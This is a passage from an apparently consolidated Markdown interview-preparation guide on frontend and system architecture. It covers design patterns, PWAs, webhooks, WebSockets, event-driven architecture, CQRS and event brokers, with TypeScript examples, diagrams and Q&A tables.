| VIPER | Single responsibility | Boilerplate | Strict mobile architecture |
| Clean | Framework independence | Higher complexity | Enterprise testable systems |
| Hexagonal | Distributed teams | Overkill for small apps | Multiple interface types |

### Screaming Architecture
The idea: the top-level directory structure should reflect business domains, not technical categories.

```
// Aligned — screams the business
pages/
  Books/
  UserProfile/
  Cart/

// Not aligned — screams the framework
components/
http/
localStorage/
```

### Vertical Slices
An implementation approach (not an architecture) — each feature is a self-contained slice with its own entities, use cases, controllers, and views.

```
features/
  create-todo/
    CreateTodoSlice.ts     (entities + use case + controller + view)
  delete-todo/
    DeleteTodoSlice.ts
  update-todo/
    UpdateTodoSlice.ts
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the Fat Controller problem? | As features grow, the controller accumulates business logic, caching, validation — becoming unmaintainable. Fix: MVP (move to Presenter) or Clean Architecture (extract Use Cases). |
| What does MVVM improve over MVP? | Two-way data binding — ViewModel state automatically syncs to View and vice versa. Vue.js's reactivity system is a classic implementation. |
| What is the key principle of Clean Architecture? | Dependency rule — outer layers depend on inner layers, never the reverse. Business logic (Entities, Use Cases) has zero dependency on frameworks, DBs, or UI. |
| What is Hexagonal Architecture best for? | Systems with multiple distributed parts needing clear contracts between the domain core and adapters. Enables teams to develop against mocked ports. |
| What is Screaming Architecture? | The principle that a codebase's top-level structure should reflect business domains (Products, Orders, Users) not technical concerns (components, hooks, services). |

---

## 26. Thick vs Thin Clients

### Overview
Thin clients push processing to the server; thick (fat) clients handle significant logic and state in the browser. The trade-off is server infrastructure cost vs client-side complexity. Modern PWAs are thick clients; traditional server-rendered MPAs are thin clients.

### Comparison Diagram

```mermaid
flowchart LR
    subgraph Thin["Thin Client — Server-heavy"]
        TC["Browser\ndisplay and input only"] <-->|"Every interaction\nneeds server round-trip"| TS["Server\nrenders HTML\nprocesses all logic"]
    end

    subgraph Thick["Thick Client — Client-heavy"]
        THC["Browser\nfull app logic\nlocal state\noffline support"] <-->|"Only data sync\nAPI calls"| THS["Server\ndata and auth only"]
    end

    classDef thin fill:#1e40af,color:#fff
    classDef thick fill:#22c55e,color:#fff
    class TC,TS thin
    class THC,THS thick
```

### Comparison Table

| Dimension | Thin Client | Thick Client |
|---|---|---|
| Processing | Server | Browser |
| Examples | Traditional MPA, static site | SPA, PWA, Google Docs, Figma |
| Offline Support | No | Yes (Service Worker) |
| Initial Load | Fast (pre-rendered) | Slower (JS bundle) |
| Server Cost | Higher | Lower |
| UX | Page reloads | App-like, instant transitions |

### Interview Talking Points

| Question | Answer |
|---|---|
| What is a Thin Client? | Server does most processing and sends pre-rendered HTML. Browser handles display and user input only. |
| What is a Thick Client? | Client handles significant logic, state, and computation in the browser. Examples: SPAs, PWAs, Google Docs. |
| What determines which to choose? | Offline requirements (thick), SEO (thin/SSR), real-time interactivity (thick), infrastructure cost (thick = cheaper server). |
| Is SSR thin or thick? | Hybrid — initial render is thin (server renders HTML), subsequent navigation is thick (client-side routing). |
| How does a PWA fit? | PWAs are thick clients — Service Workers enable offline, background sync, and push notifications, making them desktop-app-like. |

---

## 27. Software Design Patterns

### Overview
Design patterns are reusable, language-agnostic solutions to common software problems. The Gang of Four categorization — Creational, Structural, Behavioral — is the standard interview taxonomy.

### Pattern Overview Diagram

```mermaid
flowchart TD
    subgraph Creational["Creational — Object Creation"]
        SG["Singleton\none instance globally"]
        BD["Builder\nstep-by-step construction"]
        FT["Factory\ncreate without specifying class"]
    end

    subgraph Structural["Structural — Object Relationships"]
        FA["Facade\nsimplified interface to complexity"]
        AD["Adapter\nincompatible interfaces bridge"]
    end

    subgraph Behavioral["Behavioral — Object Communication"]
        ST["Strategy\ninterchangeable algorithms"]
        OB["Observer\none-to-many notification"]
    end

    classDef cr fill:#22c55e,color:#fff
    classDef st fill:#8b5cf6,color:#fff
    classDef bh fill:#1e40af,color:#fff
    class SG,BD,FT cr
    class FA,AD st
    class ST,OB bh
```

### TypeScript Implementations

```typescript
// Singleton — one instance (event bus, logger)
class EventBus {
  private static instance: EventBus;
  private listeners = new Map<string, Function[]>();

  private constructor() {}

  static getInstance(): EventBus {
    if (!EventBus.instance) EventBus.instance = new EventBus();
    return EventBus.instance;
  }

  on(event: string, cb: Function) {
    if (!this.listeners.has(event)) this.listeners.set(event, []);
    this.listeners.get(event)!.push(cb);
  }

  emit(event: string, data?: unknown) {
    this.listeners.get(event)?.forEach(cb => cb(data));
  }
}

// Factory — create without specifying exact class
interface PaymentProcessor {
  process(amount: number): Promise<void>;
}

class StripeProcessor implements PaymentProcessor {
  async process(amount: number) { /* Stripe SDK */ }
}
class PayPalProcessor implements PaymentProcessor {
  async process(amount: number) { /* PayPal SDK */ }
}

function createPaymentProcessor(type: 'stripe' | 'paypal'): PaymentProcessor {
  return type === 'stripe' ? new StripeProcessor() : new PayPalProcessor();
}

// Facade — simplify complex multi-step operation
class CheckoutFacade {
  constructor(
    private cart: CartService,
    private payment: PaymentService,
    private inventory: InventoryService,
    private notification: NotificationService,
  ) {}

  async checkout(cartId: string, paymentMethod: PaymentMethod) {
    await this.inventory.reserve(cartId);
    await this.payment.charge(paymentMethod, this.cart.total(cartId));
    await this.cart.clear(cartId);
    await this.notification.confirmOrder(cartId);
  }
}

// Observer — event-driven notification
type Listener<T> = (data: T) => void;

class Store<T> {
  private listeners: Listener<T>[] = [];

  subscribe(listener: Listener<T>) {
    this.listeners.push(listener);
    return () => { this.listeners = this.listeners.filter(l => l !== listener); };
  }

  protected notify(data: T) {
    this.listeners.forEach(l => l(data));
  }
}

// Strategy — interchangeable algorithms at runtime
type SortStrategy<T> = (items: T[]) => T[];

const sortByName: SortStrategy<Product> =
  items => [...items].sort((a, b) => a.name.localeCompare(b.name));
const sortByPrice: SortStrategy<Product> =
  items => [...items].sort((a, b) => a.price - b.price);
const sortByRating: SortStrategy<Product> =
  items => [...items].sort((a, b) => b.rating - a.rating);

function ProductList({ strategy }: { strategy: SortStrategy<Product> }) {
  const products = useProducts();
  const sorted = React.useMemo(() => strategy(products), [products, strategy]);
  return <ul>{sorted.map(p => <li key={p.id}>{p.name}</li>)}</ul>;
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the Singleton pattern and when is it dangerous? | One instance globally (logger, config). Dangerous when it holds mutable state shared across tests — breaks test isolation. Use dependency injection instead. |
| What is the difference between Factory and Builder? | Factory creates an object in one step (decides which class). Builder constructs complex objects step-by-step (fluent interface for many optional params). |
| Where is the Observer pattern used in frontend? | React Context, Redux (subscribe/dispatch), RxJS Observables, EventEmitter, CustomEvents, WebSocket handlers. |
| What is the Facade pattern useful for in a SPA? | Wrapping complex multi-step operations (checkout, auth flow) behind a simple interface so components don't orchestrate multiple services. |
| What is the Strategy pattern useful for? | Interchangeable algorithms at runtime — sorting strategies, validation rules, payment processors, rendering strategies. |

---

## Cross-Cutting Themes

### Pattern Selection Guide

```mermaid
flowchart TD
    START(["Frontend Problem"]) --> Q1{"Performance\nor Architecture?"}

    Q1 -->|"Performance"| Q2{"Initial load\nor runtime?"}
    Q2 -->|"Initial load"| Q3{"How often does\ncontent change?"}
    Q3 -->|"Never"| SSG["Use SSG\n+ CDN"]
    Q3 -->|"Hourly or daily"| ISR["Use ISR\nwith revalidate"]
    Q3 -->|"Every request"| SSR_OR["Use SSR\nor CSR if no SEO need"]
    Q2 -->|"Runtime"| Q4{"Re-renders\nor data fetching?"}
    Q4 -->|"Re-renders"| MEMO["React.memo +\nuseMemo + useCallback"]
    Q4 -->|"Data fetching"| CACHE["TanStack Query\n+ staleTime"]

    Q1 -->|"Architecture"| Q5{"Team size?"}
    Q5 -->|"1-5 engineers"| MVC2["MVC or\nClean Architecture"]
    Q5 -->|"5-20 engineers"| CLEAN2["Clean Architecture\n+ Vertical Slices"]
    Q5 -->|"20+ engineers"| MFE2["Micro Frontends\n+ Module Federation"]

    classDef decision fill:#8b5cf6,color:#fff
    classDef solution fill:#22c55e,color:#fff
    classDef start fill:#0f172a,color:#fff
    class START start
    class Q1,Q2,Q3,Q4,Q5 decision
    class SSG,ISR,SSR_OR,MEMO,CACHE,MVC2,CLEAN2,MFE2 solution
```

### Common Interview Red Flags to Avoid

| Red Flag | Why It's Wrong | Correct Answer |
|---|---|---|
| "Use SSR for everything" | SSR adds server cost and latency. Static content should be SSG/ISR, served from CDN. | Choose strategy per route: SSG for blogs, SSR for dashboards, CSR for admin panels. |
| "Store JWTs in LocalStorage" | XSS can steal LocalStorage tokens — permanent session hijack. | Store auth tokens in HttpOnly cookies — inaccessible to JS. |
| "Just use `dangerouslySetInnerHTML`" | Raw HTML rendering is the primary XSS vector. | Always sanitize with DOMPurify, or use React's default text rendering. |
| "Memo everything to be safe" | `React.memo` comparison has overhead. Memoizing trivial components costs more than re-rendering. | Profile first with React DevTools, then memo the bottlenecks. |
| "Store derived state separately" | Causes synchronization bugs — derived state gets out of sync with sources. | Compute derived values with `useMemo`. Never duplicate state. |
| "One API for all clients" | Mobile gets too much data; web may not get enough. Creates deployment coupling. | Use BFF pattern — dedicated API layer per client type. |
| "Deploy the whole frontend together" | One team blocks all others on release. | Micro Frontend Architecture — each team deploys independently. |
| "Put business logic in components" | Impossible to test without rendering; components become fat and coupled. | Separate Use Cases (pure functions), Controllers (hooks), Views (components). |
| "Offset pagination is fine for live feeds" | Data drift — new posts cause duplicates or missing items on next page. | Cursor pagination for any dataset that changes frequently. |
| "Polyfill everything for all browsers" | Unnecessary code shipped to modern browsers that don't need it. | Use Browserslist + `babel-preset-env` to polyfill only what the target browsers require. |

---

*UI Design & Architecture — Complete Guide (TypeScript / React) | Generated July 2026*


---

<a id="document-004"></a>
## Source: `consolidated_md\Description-UI-Design-Implementation-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# UI Design Implementation Concepts — Complete Guide (TypeScript / React)

---

## Table of Contents

1. [Progressive Web Apps (PWAs)](#1-progressive-web-apps-pwas)
2. [Headless Architecture](#2-headless-architecture)
3. [Data Pipeline Architecture](#3-data-pipeline-architecture)
4. [Webhooks](#4-webhooks)
5. [WebSockets](#5-websockets)
6. [Webhooks vs WebSockets](#6-webhooks-vs-websockets)
7. [Event-Driven Architecture (EDA)](#7-event-driven-architecture-eda)
8. [CQRS — Command Query Responsibility Segregation](#8-cqrs--command-query-responsibility-segregation)
9. [Event Brokers](#9-event-brokers)
10. [Common Architecture Implementations](#10-common-architecture-implementations)
11. [Netflix Architecture](#11-netflix-architecture)
12. [Mobile Design Best Practices](#12-mobile-design-best-practices)
13. [Top 5 Mobile System Design Concepts](#13-top-5-mobile-system-design-concepts)
14. [SOLID Principles in UI](#14-solid-principles-in-ui)
15. [Cross-Cutting Themes](#cross-cutting-themes)

---

## 1. Progressive Web Apps (PWAs)

### Overview
PWAs combine the reach of the web with the capabilities of native apps — offline support, push notifications, and home screen installation — using standard web technologies. Companies like Twitter, Spotify, and Uber have achieved dramatic performance improvements by adopting PWAs.

### PWA Architecture Diagram

```mermaid
flowchart TD
    USER["User Browser"] --> SW["Service Worker\n(background script)"]
    SW -->|"Cache HIT"| CACHE["Cache Storage\n(offline assets)"]
    SW -->|"Cache MISS"| NET["Network\n(origin server)"]
    NET -->|"Response"| SW
    SW -->|"Update cache"| CACHE
    CACHE --> USER
    NET --> USER

    subgraph PWA_Features["PWA Feature Stack"]
        HTTPS["HTTPS\nRequired"]
        MANIFEST["Web App Manifest\nInstallability"]
        PUSH["Push API\nNotifications"]
        SHELL["App Shell\nFast initial load"]
    end

    classDef sw fill:#8b5cf6,color:#fff
    classDef cache fill:#22c55e,color:#fff
    classDef net fill:#1e40af,color:#fff
    classDef feature fill:#f59e0b,color:#fff
    class SW sw
    class CACHE cache
    class NET net
    class HTTPS,MANIFEST,PUSH,SHELL feature
```

### Core PWA Features

| Feature | Purpose | Technology |
|---|---|---|
| Service Worker | Offline support, background sync, push | `navigator.serviceWorker.register()` |
| Web App Manifest | Installability, app metadata | `manifest.json` |
| HTTPS | Security requirement | TLS certificate |
| Push Notifications | Re-engagement | Push API + Service Worker |
| App Shell Architecture | Fast initial render | Static shell + dynamic content |

### Implementation

```typescript
// 1. Register Service Worker
if ('serviceWorker' in navigator) {
  window.addEventListener('load', async () => {
    const registration = await navigator.serviceWorker.register('/sw.js');
    console.log('SW registered:', registration.scope);
  });
}

// 2. Service Worker (sw.js) — Workbox approach
import { precacheAndRoute } from 'workbox-precaching';
import { registerRoute } from 'workbox-routing';
import { StaleWhileRevalidate, CacheFirst, NetworkFirst } from 'workbox-strategies';

precacheAndRoute(self.__WB_MANIFEST); // precache build artifacts

// App shell — cache first
registerRoute(
  ({ request }) => request.mode === 'navigate',
  new NetworkFirst({ cacheName: 'pages' })
);

// Images — cache first with expiration
registerRoute(
  ({ request }) => request.destination === 'image',
  new CacheFirst({ cacheName: 'images' })
);

// API — network first with offline fallback
registerRoute(
  ({ url }) => url.pathname.startsWith('/api/'),
  new NetworkFirst({ cacheName: 'api', networkTimeoutSeconds: 3 })
);

// 3. Web App Manifest
// public/manifest.json
const manifest = {
  name: 'My PWA',
  short_name: 'PWA',
  description: 'A Progressive Web Application',
  start_url: '/',
  display: 'standalone',
  background_color: '#ffffff',
  theme_color: '#0078D4',
  icons: [
    { src: '/icons/icon-192.png', sizes: '192x192', type: 'image/png' },
    { src: '/icons/icon-512.png', sizes: '512x512', type: 'image/png', purpose: 'maskable' }
  ]
};
```

### Real-World PWA Impact

| Company | Improvement |
|---|---|
| Twitter Lite | 70% less data, 65% more pages/session |
| Uber | Loads in < 3s on 2G, millions of new users in developing markets |
| Pinterest | 60% more engagements vs mobile web |
| Flipkart | 70% increase in conversions |

### Steps to Build a PWA

1. Plan features and offline requirements
2. Build frontend (React/Vue/vanilla)
3. Implement Service Worker (Workbox recommended)
4. Set up HTTPS (required)
5. Add Web App Manifest
6. Test with Lighthouse PWA audit
7. Optimize (Core Web Vitals, bundle size)
8. Deploy to production
9. Register for push notifications (optional)
10. Monitor and iterate

### Interview Talking Points

| Question | Answer |
|---|---|
| What makes a web app a PWA? | HTTPS + Service Worker with fetch handler + valid Web App Manifest with name, icons, start_url, display. Lighthouse verifies installability. |
| What is App Shell Architecture? | Cache the minimal UI shell (header, nav, skeleton) statically. Dynamic content loaded on demand. Shell loads instantly from cache; data streams in. |
| Why are PWAs more secure than some native apps? | Served over HTTPS only. No side-loading — served from the web. Service Workers can't access arbitrary file system. |
| What are the PWA limitations on iOS? | Limited push notification support (iOS 16.4+), no background sync, restricted Web APIs. All iOS browsers use WebKit engine. |
| What is `workbox-precaching`? | Workbox module that creates and manages a precache manifest from build artifacts — ensures all app shell assets are cached on Service Worker install. |

---

## 2. Headless Architecture

### Overview
Headless architecture completely decouples the frontend (presentation layer) from the backend (content/data management). The backend exposes only APIs; the frontend can be any technology consuming those APIs. This enables omnichannel delivery — same backend serves web, mobile, IoT, and third-party integrations.

### Architecture Diagram

```mermaid
flowchart TD
    subgraph Headless["Headless Architecture"]
        BACKEND["Headless CMS / Backend\nData + Business Logic\nAPI only output"] -->|"REST / GraphQL"| WEB["Web App\nNext.js / React"]
        BACKEND -->|"REST / GraphQL"| MOB["Mobile App\nReact Native / Flutter"]
        BACKEND -->|"REST / GraphQL"| IOT["IoT / Kiosk\nCustom client"]
        BACKEND -->|"REST / GraphQL"| TP["Third-Party\nIntegrations"]
    end

    subgraph Traditional["Traditional / Coupled Architecture"]
        MONO["Monolithic CMS\nWordPress, Drupal\nBackend + Frontend tightly coupled"] --> ONLY["Single Web Output\nServer-rendered HTML only"]
    end

    classDef head fill:#22c55e,color:#fff
    classDef trad fill:#f59e0b,color:#fff
    classDef client fill:#8b5cf6,color:#fff
    class BACKEND head
    class MONO,ONLY trad
    class WEB,MOB,IOT,TP client
```

### Headless vs Decoupled vs Traditional

| Feature | Traditional | Headless | Decoupled |
|---|---|---|---|
| Frontend/Backend | Tightly coupled | Completely separate | Mostly separate, some coupling |
| Output Channels | Single (web) | Any — web, mobile, IoT | Multiple, with some shared layers |
| Frontend Tech | Dictated by CMS | Any framework | Mostly free choice |
| Development Speed | Slower (coupled deploys) | Fast (independent deploys) | Medium |
| Complexity | Low | High | Medium |
| Example | WordPress | Contentful + Next.js | Drupal Decoupled |

### Interview Talking Points

| Question | Answer |
|---|---|
| What is Headless CMS? | A content management system that stores and delivers content via API — no built-in frontend. Examples: Contentful, Sanity, Strapi. Your team builds the frontend. |
| What is the main advantage of headless for enterprises? | Omnichannel delivery — one content backend serves web, mobile, smart TV, kiosk from the same API. Faster frontend iteration without backend deploy. |
| What is the key disadvantage of headless? | Higher complexity — two systems to maintain, specialized skills needed for both, more initial setup work than traditional CMS. |
| When would you NOT use headless? | Small sites, limited budget, teams without frontend expertise, content editors who need WYSIWYG control over layout. |

---

## 3. Data Pipeline Architecture

### Overview
A data pipeline moves data from collection points through processing stages to analytical or operational outputs. Each stage transforms or enriches the data before passing it downstream.

### Data Pipeline Diagram

```mermaid
flowchart TD
    subgraph Collect["1. Collect"]
        DS["Data Sources\nDatabases, Files"]
        DST["Data Streams\nKafka, Kinesis"]
        APP["Applications\nAPIs, Events"]
    end

    subgraph Ingest["2. Ingest"]
        EQ["Event Queue\nKafka / RabbitMQ"]
    end

    subgraph Store["3. Store"]
        DL["Data Lake\nAzure Data Lake, S3"]
        DW["Data Warehouse\nSnowflake, BigQuery"]
        DLH["Data Lakehouse\nDelta Lake, Apache Iceberg"]
    end

    subgraph Compute["4. Compute"]
        BATCH["Batch Processing\nApache Spark"]
        STREAM["Stream Processing\nApache Flink, Spark Streaming"]
    end

    subgraph Output["5. Output"]
        BI["BI Tools\nPower BI, Tableau"]
        DASH["Dashboards"]
        DS2["Data Science\nML Model Training"]
        SA["Stream Analytics"]
    end

    Collect --> Ingest --> Store --> Compute --> Output

    classDef collect fill:#1e40af,color:#fff
    classDef ingest fill:#8b5cf6,color:#fff
    classDef store fill:#22c55e,color:#fff
    classDef compute fill:#f59e0b,color:#fff
    classDef output fill:#ef4444,color:#fff
    class DS,DST,APP collect
    class EQ ingest
    class DL,DW,DLH store
    class BATCH,STREAM compute
    class BI,DASH,DS2,SA output
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the difference between a Data Lake and Data Warehouse? | Data Lake: raw, unstructured data at any scale (schema-on-read). Data Warehouse: structured, processed data optimized for analytical queries (schema-on-write). |
| What is a Data Lakehouse? | Combines Lake (raw storage, any format) with Warehouse (ACID transactions, schema enforcement). Technologies: Delta Lake, Apache Iceberg, Apache Hudi. |
| What is the difference between batch and stream processing? | Batch: process accumulated data at intervals (daily reports). Stream: process data continuously as it arrives (real-time dashboards, fraud detection). |
| What is Apache Kafka's role in a data pipeline? | High-throughput distributed message queue and event streaming platform. Decouples producers from consumers, provides durability (messages persisted to disk), and enables replay. |

---

## 4. Webhooks

### Overview
A webhook is an HTTP callback that one application sends to another when a specific event occurs. Unlike polling (client repeatedly asks), webhooks push data instantly — event-driven, server-to-server communication.

### Webhook Flow Diagram

```mermaid
sequenceDiagram
    participant S as Source System (GitHub)
    participant W as Webhook Endpoint (Your Server)
    participant DB as Your Database

    Note over S,W: One-time setup: register webhook URL
    S->>S: Event occurs (PR merged)
    S->>W: POST /webhook with event payload (JSON)
    W->>W: Validate signature (HMAC)
    W->>DB: Process and store event data
    W-->>S: 200 OK (acknowledge receipt)
```

### Implementation

```typescript
import { createHmac } from 'crypto';
import express from 'express';

const app = express();
app.use(express.raw({ type: 'application/json' })); // raw body for signature validation

app.post('/webhook', (req, res) => {
  // 1. Validate webhook signature (prevents spoofing)
  const signature = req.headers['x-hub-signature-256'] as string;
  const expectedSig = 'sha256=' + createHmac('sha256', process.env.WEBHOOK_SECRET!)
    .update(req.body)
    .digest('hex');

  if (signature !== expectedSig) {
    return res.status(401).json({ error: 'Invalid signature' });
  }

  // 2. Acknowledge immediately — process async (prevent timeout)
  res.status(200).json({ received: true });

  // 3. Process event asynchronously
  const event = JSON.parse(req.body.toString());
  processWebhookEvent(event).catch(console.error);
});

async function processWebhookEvent(event: WebhookEvent) {
  switch (event.type) {
    case 'payment.completed':
      await fulfillOrder(event.data);
      break;
    case 'user.created':
      await sendWelcomeEmail(event.data);
      break;
  }
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is a webhook? | An HTTP POST callback sent by one system to another when an event occurs. Event-driven — no polling needed. |
| How do you validate webhook authenticity? | HMAC signature validation — sender signs the payload with a shared secret; receiver recomputes and compares. Reject requests with invalid signatures. |
| What should you do if webhook processing fails? | Return 200 immediately to acknowledge receipt. Process asynchronously. Implement retry logic with exponential backoff. Use a dead letter queue for failed events. |
| What is webhook idempotency? | Webhooks can be delivered multiple times (retry on failure). Use the event ID to detect and skip duplicate processing. |

---

## 5. WebSockets

### Overview
WebSocket is a protocol providing full-duplex, persistent communication over a single TCP connection. Unlike HTTP (request-response, connection closes), WebSocket keeps the connection open for continuous bidirectional data exchange.

### WebSocket Lifecycle Diagram

```mermaid
sequenceDiagram
    participant C as Client Browser
    participant S as Server

    C->>S: HTTP Upgrade Request\nUpgrade: websocket
    S-->>C: 101 Switching Protocols
    Note over C,S: Persistent TCP connection established

    C->>S: Message: "join room 42"
    S->>C: Message: "user X joined"
    S->>C: Message: "new message from Y"
    C->>S: Message: "send: Hello!"
    S->>C: Message: "broadcast to room"

    C->>S: Close frame
    S-->>C: Close frame
    Note over C,S: Connection closed
```

### Implementation

```typescript
// Server (Node.js + ws library)
import { WebSocketServer, WebSocket } from 'ws';

const wss = new WebSocketServer({ port: 8080 });
const rooms = new Map<string, Set<WebSocket>>();

wss.on('connection', (ws, req) => {
  const roomId = new URL(req.url!, 'http://localhost').searchParams.get('room') ?? 'default';

  if (!rooms.has(roomId)) rooms.set(roomId, new Set());
  rooms.get(roomId)!.add(ws);

  ws.on('message', (data) => {
    // Broadcast to all clients in the room
    const message = JSON.stringify({ text: data.toString(), timestamp: Date.now() });
    rooms.get(roomId)?.forEach(client => {
      if (client !== ws && client.readyState === WebSocket.OPEN) {
        client.send(message);
      }
    });
  });

  ws.on('close', () => {
    rooms.get(roomId)?.delete(ws);
  });
});

// Client (React hook)
function useWebSocket(url: string) {
  const wsRef = React.useRef<WebSocket | null>(null);
  const [messages, setMessages] = React.useState<string[]>([]);
  const [status, setStatus] = React.useState<'connecting' | 'open' | 'closed'>('connecting');

  React.useEffect(() => {
    wsRef.current = new WebSocket(url);
    wsRef.current.onopen = () => setStatus('open');
    wsRef.current.onclose = () => setStatus('closed');
    wsRef.current.onmessage = (e) => setMessages(prev => [...prev, e.data]);
    return () => wsRef.current?.close();
  }, [url]);

  const send = React.useCallback((msg: string) => {
    if (wsRef.current?.readyState === WebSocket.OPEN) wsRef.current.send(msg);
  }, []);

  return { messages, send, status };
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the WebSocket handshake? | Starts as an HTTP request with `Upgrade: websocket` header. Server responds with `101 Switching Protocols`. After this, the TCP connection is used for WebSocket frames. |
| How do WebSockets scale horizontally? | Use a pub/sub message broker (Redis Pub/Sub, Kafka) so any server instance can receive and forward messages to any connected client across the cluster. |
| What is the difference between WebSocket and HTTP/2 Server Push? | WebSocket: application-level bidirectional protocol. HTTP/2 Server Push: server pushes HTTP resources proactively — not a general-purpose messaging protocol. |
| When would you use SSE instead of WebSocket? | When only the server needs to push data (notifications, live feeds). SSE is simpler, works over standard HTTP, auto-reconnects, and scales better. |

---

## 6. Webhooks vs WebSockets

### Comparison Diagram

```mermaid
flowchart LR
    subgraph Webhook["Webhook — Event-triggered HTTP POST"]
        WH_S["Source System"] -->|"POST /webhook on event"| WH_R["Receiver\none-way"]
    end

    subgraph WebSocket["WebSocket — Persistent bidirectional"]
        WS_C["Client"] <-->|"Full-duplex\npersistent TCP"| WS_S["Server"]
    end

    classDef webhook fill:#8b5cf6,color:#fff
    classDef ws fill:#22c55e,color:#fff
    class WH_S,WH_R webhook
    class WS_C,WS_S ws
```

| Dimension | Webhook | WebSocket |
|---|---|---|
| Direction | One-way (server → client) | Two-way (client ↔ server) |
| Protocol | HTTP | `ws://` or `wss://` |
| Lifespan | Event-triggered, short-lived | Persistent, open connection |
| Use Case | Notifications, integrations, automation | Live chat, gaming, collaboration tools |
| Scalability | Easy — stateless HTTP | Harder — stateful connections |
| Latency | Slight delay per event | Instant, ultra-low |

**When to use Webhooks:** Payment notifications, CI/CD triggers, CRM sync, infrequent event-driven server-to-server communication.

**When to use WebSockets:** Live chat, collaborative editing, multiplayer games, real-time dashboards, stock tickers.

---

## 7. Event-Driven Architecture (EDA)

### Overview
EDA is an architectural pattern where components communicate by producing and consuming events asynchronously through a message broker. Producers don't know who consumes their events — achieving maximum decoupling, scalability, and resilience.

### EDA Architecture Diagram

```mermaid
flowchart TD
    subgraph Producers["Event Producers"]
        P1["Payment Service\npublishes: payment.completed"]
        P2["User Service\npublishes: user.registered"]
        P3["Inventory Service\npublishes: stock.low"]
    end

    BROKER["Event Broker\nKafka / RabbitMQ / Azure Service Bus\n(routes, persists, delivers events)"]

    subgraph Consumers["Event Consumers"]
        C1["Fulfillment Service\nsubscribes: payment.completed"]
        C2["Email Service\nsubscribes: user.registered, payment.completed"]
        C3["Analytics Service\nsubscribes: all events"]
        C4["Notification Service\nsubscribes: stock.low"]
    end

    P1 & P2 & P3 --> BROKER
    BROKER --> C1 & C2 & C3 & C4

    classDef producer fill:#1e40af,color:#fff
    classDef broker fill:#8b5cf6,color:#fff
    classDef consumer fill:#22c55e,color:#fff
    class P1,P2,P3 producer
    class BROKER broker
    class C1,C2,C3,C4 consumer
```

### EDA Design Patterns

```mermaid
flowchart TD
    subgraph EN["Event Notification"]
        EN1["Service A\nActs on event"] --> ENB["Broker"] --> EN2["Service B\nreacts independently"]
    end

    subgraph EC["Event-Carried State Transfer"]
        EC1["Publisher\nsends full state change"] --> ECB["Broker"] --> EC2["Consumer\nhas all context — no extra query"]
    end

    subgraph ES["Event Sourcing"]
        ES1["Write"] --> ESS["Event Store\n(immutable log)"] --> ES2["Rebuild state\nby replaying events"]
    end

    subgraph CQRS2["CQRS"]
        CQ1["Write DB\ncommand store"] -->|"async projection"| CQ2["Read DB\noptimized query store"]
    end
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the core benefit of EDA? | High decoupling — producers don't know consumers. Add new consumers without changing producers. Each service scales independently. |
| What is Event Notification pattern? | A service publishes a notification (e.g., "payment processed") without including full data. Consumers query for details if needed. Lightweight but requires additional lookups. |
| What is Event-Carried State Transfer? | The event payload contains all state change data. Consumers have full context without querying back. More data per event but eliminates round-trips. |
| What is Event Sourcing? | Instead of storing current state, store every event that led to the current state. The state can be reconstructed by replaying events. Enables audit log, time-travel queries, and rollback. |
| What are the challenges of EDA? | Eventual consistency (consumers may be behind), debugging distributed traces, event schema evolution, and storage overhead for event logs. |

---

## 8. CQRS — Command Query Responsibility Segregation

### Overview
CQRS separates read and write operations into distinct models. Write commands update an event store (or command DB); read queries use a separately optimized read database updated asynchronously. This allows independent scaling and optimization of reads vs writes.

### CQRS Architecture

```mermaid
flowchart TD
    CLIENT["Client Application"]

    CLIENT -->|"COMMAND: CreateOrder"| CMD["Command Handler\nValidate + Write"]
    CMD --> CDB["Write DB\nCommand Store\nEvent Sourced"]
    CDB -->|"Publishes event\nasync"| QUEUE["Message Queue\nKafka / Service Bus"]
    QUEUE -->|"Updates projection"| RDB["Read DB\nOptimized for queries\nDenormalized views"]
    CLIENT -->|"QUERY: GetOrders"| QRY["Query Handler\nRead Only"]
    QRY --> RDB

    classDef write fill:#ef4444,color:#fff
    classDef read fill:#22c55e,color:#fff
    classDef queue fill:#8b5cf6,color:#fff
    class CMD,CDB write
    class QRY,RDB read
    class QUEUE queue
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What problem does CQRS solve? | Single DB for both reads and writes creates contention. CQRS separates them — write DB optimized for consistency, read DB optimized for query performance (denormalized, cached views). |
| What is eventual consistency in CQRS? | The read DB is updated asynchronously after the write. There is a brief window where reads return stale data. Acceptable for most use cases. |
| When would you NOT use CQRS? | Simple CRUD applications where read/write patterns are similar. CQRS adds complexity — justify it with actual scaling needs. |
| How does CQRS relate to Event Sourcing? | Often combined: Event Sourcing stores all writes as immutable events; CQRS uses those events to build read-optimized projections. They're separate patterns but complement each other. |

---

## 9. Event Brokers

### Overview
An event broker is the central component of EDA — it receives events from producers, routes them to subscribed consumers, and provides durability (events persisted if consumer is offline). It decouples producers from consumers completely.

### Event Broker Architecture

```mermaid
flowchart LR
    P1["Producer A"] -->|"Publish"| BROKER["Event Broker"]
    P2["Producer B"] -->|"Publish"| BROKER
    BROKER -->|"Route + Filter"| C1["Consumer 1\nSubscribed to topic A"]
    BROKER -->|"Route + Filter"| C2["Consumer 2\nSubscribed to topic A + B"]
    BROKER -->|"Buffer"| DLQ["Dead Letter Queue\nFailed messages"]

    classDef producer fill:#1e40af,color:#fff
    classDef broker fill:#8b5cf6,color:#fff
    classDef consumer fill:#22c55e,color:#fff
    classDef dlq fill:#ef4444,color:#fff
    class P1,P2 producer
    class BROKER broker
    class C1,C2 consumer
    class DLQ dlq
```

### Broker Comparison

| Broker | Type | Best For |
|---|---|---|
| Apache Kafka | Log-based streaming | High-throughput, event sourcing, audit logs |
| RabbitMQ | Message queue | Task queues, routing, RPC patterns |
| Amazon SQS/SNS | Managed cloud | AWS-native serverless workloads |
| Azure Service Bus | Managed cloud | Enterprise workflows, sessions, DLQ |
| Google Pub/Sub | Managed cloud | GCP-native real-time analytics |

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the difference between Kafka and RabbitMQ? | Kafka: log-based, messages retained for configurable time, consumers can replay. RabbitMQ: message queue, messages deleted after acknowledgment, supports complex routing. |
| What is a Dead Letter Queue (DLQ)? | A queue where messages are sent after repeated processing failures. Enables manual inspection and retry without losing the event. |
